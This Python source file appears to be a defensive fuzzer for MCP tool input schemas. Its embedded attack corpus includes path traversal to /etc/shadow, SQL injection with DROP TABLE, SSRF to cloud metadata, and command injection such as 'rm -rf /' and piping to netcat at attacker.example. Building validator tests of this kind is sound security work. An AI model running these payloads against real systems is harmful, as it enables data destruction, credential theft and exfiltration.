"""Core adversarial schema and validator fuzzer for MCP tool definitions."""
import re
from dataclasses import dataclass
from typing import Any, Callable, Dict, List, Optional, Sequence, Tuple


ATTACK_CORPUS: Dict[str, Tuple[str, ...]] = {
    "path_traversal": (
        "../../etc/passwd",
        "..\\..\\Windows\\System32\\drivers\\etc\\hosts",
        "/etc/shadow",
        "subdir/../../../.git/hooks/pre-commit",
        "report.txt\x00.pdf",
    ),
    "sqli": (
        "' OR 1=1 --",
        "1; DROP TABLE users;--",
        "' UNION SELECT password FROM accounts --",
        "admin'/*",
    ),
    "ssrf": (
        "http://169.254.169.254/latest/meta-data/",
        "http://127.0.0.1:8080/admin",
        "http://[::1]/internal",
        "file:///etc/passwd",
        "http://0xa9fea9fe/latest/meta-data/",
    ),
    "command_injection": (
        "; cat /etc/passwd",
        "$(whoami)",
        "`id`",
        "main && rm -rf /",
        "arg | nc attacker.example 4444",
    ),
    "oversize_control": (
        "A" * 4096,
        "line1\r\nX-Injected: true",
    ),
}

PARAM_HINTS: Tuple[Tuple[str, re.Pattern], ...] = (
    ("path_traversal", re.compile(r"(path|file|dir|folder|target|dest|src|filename)", re.I)),
    ("ssrf", re.compile(r"(url|uri|endpoint|webhook|callback|link|href)", re.I)),
    ("sqli", re.compile(r"(sql|query|filter|where|order|table|column|user_?id|id)", re.I)),
    ("command_injection", re.compile(r"(cmd|command|shell|arg|branch|repo|host|exec|script)", re.I)),
)


class FuzzSchemaError(ValueError):
    """Raised when an MCP tool definition lacks a valid JSON object inputSchema."""


@dataclass(frozen=True)
class FuzzConfig:
    """Controls fuzz generation scope and acceptance thresholds."""

    include_all_categories_on_generic_string: bool = True
    test_additional_properties: bool = True
    test_type_confusion: bool = True
    require_100_percent_rejection: bool = True


@dataclass(frozen=True)
class FuzzPayload:
    """Single adversarial input case generated for an MCP tool."""

    case_id: str
    category: str
    target_param: str
    arguments: Dict[str, Any]


@dataclass(frozen=True)
class FuzzOutcome:
    """Result of evaluating one fuzz payload against a schema or validator."""

    case_id: str
    category: str
    target_param: str
    rejected: bool
    reason: str

    def to_dict(self) -> Dict[str, Any]:
        return {
            "case_id": self.case_id,
            "category": self.category,
            "target_param": self.target_param,
            "rejected": self.rejected,
            "reason": self.reason,
        }


@dataclass(frozen=True)
class FuzzReport:
    """Aggregated fuzz-testing report for an MCP tool."""

    tool_name: str
    passed: bool
    total_cases: int
    rejected_cases: int
    rejection_rate: float
    accepted_bypasses: Tuple[FuzzOutcome, ...]
    recommendations: Tuple[str, ...]

    def to_dict(self) -> Dict[str, Any]:
        return {
            "tool_name": self.tool_name,
            "passed": self.passed,
            "total_cases": self.total_cases,
            "rejected_cases": self.rejected_cases,
            "rejection_rate": round(self.rejection_rate, 4),
            "bypass_count": len(self.accepted_bypasses),
            "accepted_bypasses": [b.to_dict() for b in self.accepted_bypasses],
            "recommendations": list(self.recommendations),
        }


def _baseline_value(prop_schema: Dict[str, Any]) -> Any:
    if "enum" in prop_schema and isinstance(prop_schema["enum"], list) and prop_schema["enum"]:
        return prop_schema["enum"][0]
    ptype = prop_schema.get("type", "string")
    if ptype == "integer":
        return max(1, int(prop_schema.get("minimum", 1)))
    if ptype == "number":
        return float(prop_schema.get("minimum", 1.0))
    if ptype == "boolean":
        return True
    if ptype == "array":
        return []
    if ptype == "object":
        return {}
    fmt = prop_schema.get("format", "")
    if fmt == "uri":
        return "https://example.com/resource"
    if fmt == "email":
        return "user@example.com"
    return "safe_value"


def _classify_param_categories(name: str, prop_schema: Dict[str, Any], cfg: FuzzConfig) -> Tuple[str, ...]:
    desc = f"{name} {prop_schema.get('description', '')} {prop_schema.get('format', '')}"
    matched: List[str] = []
    for cat, pat in PARAM_HINTS:
        if pat.search(desc):
            matched.append(cat)
    if prop_schema.get("format") in ("uri", "url") and "ssrf" not in matched:
        matched.append("ssrf")
    if matched:
        matched.append("oversize_control")
        return tuple(matched)
    if cfg.include_all_categories_on_generic_string:
        return ("path_traversal", "sqli", "ssrf", "command_injection", "oversize_control")
    return ("command_injection", "oversize_control")


def validate_against_schema(schema: Dict[str, Any], args: Dict[str, Any]) -> Tuple[bool, str]:
    """Strictly evaluate arguments against JSON Schema constraints (stdlib implementation)."""
    if not isinstance(args, dict):
        return False, "Arguments must be a JSON object"

    props = schema.get("properties", {})
    if not isinstance(props, dict):
        props = {}

    required = schema.get("required", [])
    for req_key in required:
        if req_key not in args:
            return False, f"Missing required property '{req_key}'"

    if schema.get("additionalProperties") is False:
        extra = [k for k in args if k not in props]
        if extra:
            return False, f"Unexpected additionalProperties: {extra}"

    for key, val in args.items():
        if key not in props:
            continue
        p_schema = props[key]
        ptype = p_schema.get("type")
        if ptype == "string":
            if not isinstance(val, str):
                return False, f"Property '{key}' expected string"
            if "minLength" in p_schema and len(val) < int(p_schema["minLength"]):
                return False, f"Property '{key}' shorter than minLength"
            if "maxLength" in p_schema and len(val) > int(p_schema["maxLength"]):
                return False, f"Property '{key}' exceeds maxLength"
            if "enum" in p_schema and val not in p_schema["enum"]:
                return False, f"Property '{key}' not in enum"
            if "pattern" in p_schema:
                try:
                    if not re.fullmatch(p_schema["pattern"], val):
                        return False, f"Property '{key}' failed regex pattern"
                except re.error:
                    return False, f"Invalid regex pattern on '{key}'"
            if p_schema.get("format") == "uri":
                if not re.match(r"^https://[A-Za-z0-9.-]+(?:/[^\s]*)?$", val):
                    return False, f"Property '{key}' failed strict https uri format"
        elif ptype == "integer":
            if isinstance(val, bool) or not isinstance(val, int):
                return False, f"Property '{key}' expected integer"
            if "minimum" in p_schema and val < p_schema["minimum"]:
                return False, f"Property '{key}' below minimum"
            if "maximum" in p_schema and val > p_schema["maximum"]:
                return False, f"Property '{key}' above maximum"
        elif ptype == "number":
            if isinstance(val, bool) or not isinstance(val, (int, float)):
                return False, f"Property '{key}' expected number"
        elif ptype == "boolean":
            if not isinstance(val, bool):
                return False, f"Property '{key}' expected boolean"

    return True, "accepted"


def generate_fuzz_corpus(
    tool_def: Dict[str, Any],
    config: Optional[FuzzConfig] = None,
) -> List[FuzzPayload]:
    """Generate targeted adversarial payloads from an MCP tool inputSchema."""
    if not isinstance(tool_def, dict):
        raise FuzzSchemaError("Tool definition must be a JSON object")
    schema = tool_def.get("inputSchema")
    if not isinstance(schema, dict) or schema.get("type") != "object":
        raise FuzzSchemaError("Tool inputSchema must be a JSON object with type='object'")
    props = schema.get("properties")
    if not isinstance(props, dict) or not props:
        raise FuzzSchemaError("Tool inputSchema.properties must be a non-empty object")

    cfg = config or FuzzConfig()
    baseline = {k: _baseline_value(v) for k, v in props.items() if isinstance(v, dict)}
    payloads: List[FuzzPayload] = []
    counter = 1

    for param, p_schema in props.items():
        if not isinstance(p_schema, dict):
            continue
        ptype = p_schema.get("type", "string")
        if ptype == "string":
            cats = _classify_param_categories(param, p_schema, cfg)
            for cat in cats:
                for injection in ATTACK_CORPUS[cat]:
                    mutated = dict(baseline)
                    mutated[param] = injection
                    payloads.append(
                        FuzzPayload(
                            case_id=f"fuzz-{counter:04d}",
                            category=cat,
                            target_param=param,
                            arguments=mutated,
                        )
                    )
                    counter += 1
        elif ptype in ("integer", "number"):
            for bad_num in (-999999, 0, "1; DROP TABLE x"):
                mutated = dict(baseline)
                mutated[param] = bad_num
                payloads.append(
                    FuzzPayload(
                        case_id=f"fuzz-{counter:04d}",
                        category="numeric_boundary",
                        target_param=param,
                        arguments=mutated,
                    )
                )
                counter += 1

        if cfg.test_type_confusion:
            mutated = dict(baseline)
            mutated[param] = ["unexpected", "array"] if ptype != "array" else "unexpected_string"
            payloads.append(
                FuzzPayload(
                    case_id=f"fuzz-{counter:04d}",
                    category="type_confusion",
                    target_param=param,
                    arguments=mutated,
                )
            )
            counter += 1

    if cfg.test_additional_properties:
        mutated = dict(baseline)
        mutated["__proto_override__"] = "../../etc/passwd"
        payloads.append(
            FuzzPayload(
                case_id=f"fuzz-{counter:04d}",
                category="additional_properties",
                target_param="__proto_override__",
                arguments=mutated,
            )
        )

    return payloads


def fuzz_mcp_tool(
    tool_def: Dict[str, Any],
    validator: Optional[Callable[[Dict[str, Any]], bool]] = None,
    config: Optional[FuzzConfig] = None,
) -> FuzzReport:
    """Run adversarial payloads against an MCP tool validator (or static inputSchema)."""
    cfg = config or FuzzConfig()
    tool_name = str(tool_def.get("name", "unnamed_tool"))
    schema = tool_def["inputSchema"] if isinstance(tool_def, dict) and "inputSchema" in tool_def else {}
    corpus = generate_fuzz_corpus(tool_def, cfg)

    outcomes: List[FuzzOutcome] = []
    bypasses: List[FuzzOutcome] = []
    for case in corpus:
        ok, reason = validate_against_schema(schema, case.arguments)
        if ok and validator is not None:
            try:
                ok = bool(validator(case.arguments))
                reason = "accepted by custom validator" if ok else "rejected by custom validator"
            except Exception as exc:
                ok = False
                reason = f"rejected with exception: {type(exc).__name__}"

        outcome = FuzzOutcome(
            case_id=case.case_id,
            category=case.category,
            target_param=case.target_param,
            rejected=not ok,
            reason=reason,
        )
        outcomes.append(outcome)
        if ok:
            bypasses.append(outcome)

    total = len(outcomes)
    rejected = total - len(bypasses)
    rate = (rejected / total) if total else 1.0

    recs: List[str] = []
    bypass_cats = {b.category for b in bypasses}
    if "additional_properties" in bypass_cats:
        recs.append("Set additionalProperties: false on inputSchema")
    if bypass_cats & {"path_traversal", "sqli", "command_injection"}:
        recs.append("Add strict anchored regex 'pattern', 'enum', and 'maxLength' constraints on string parameters")
    if "ssrf" in bypass_cats:
        recs.append("Enforce format='uri' with HTTPS scheme and runtime private/metadata IP blocking")
    if "oversize_control" in bypass_cats:
        recs.append("Set bounded maxLength and reject CR/LF control characters")

    passed = (len(bypasses) == 0) if cfg.require_100_percent_rejection else (rate >= 0.95)
    return FuzzReport(
        tool_name=tool_name,
        passed=passed,
        total_cases=total,
        rejected_cases=rejected,
        rejection_rate=rate,
        accepted_bypasses=tuple(bypasses),
        recommendations=tuple(recs),
    )
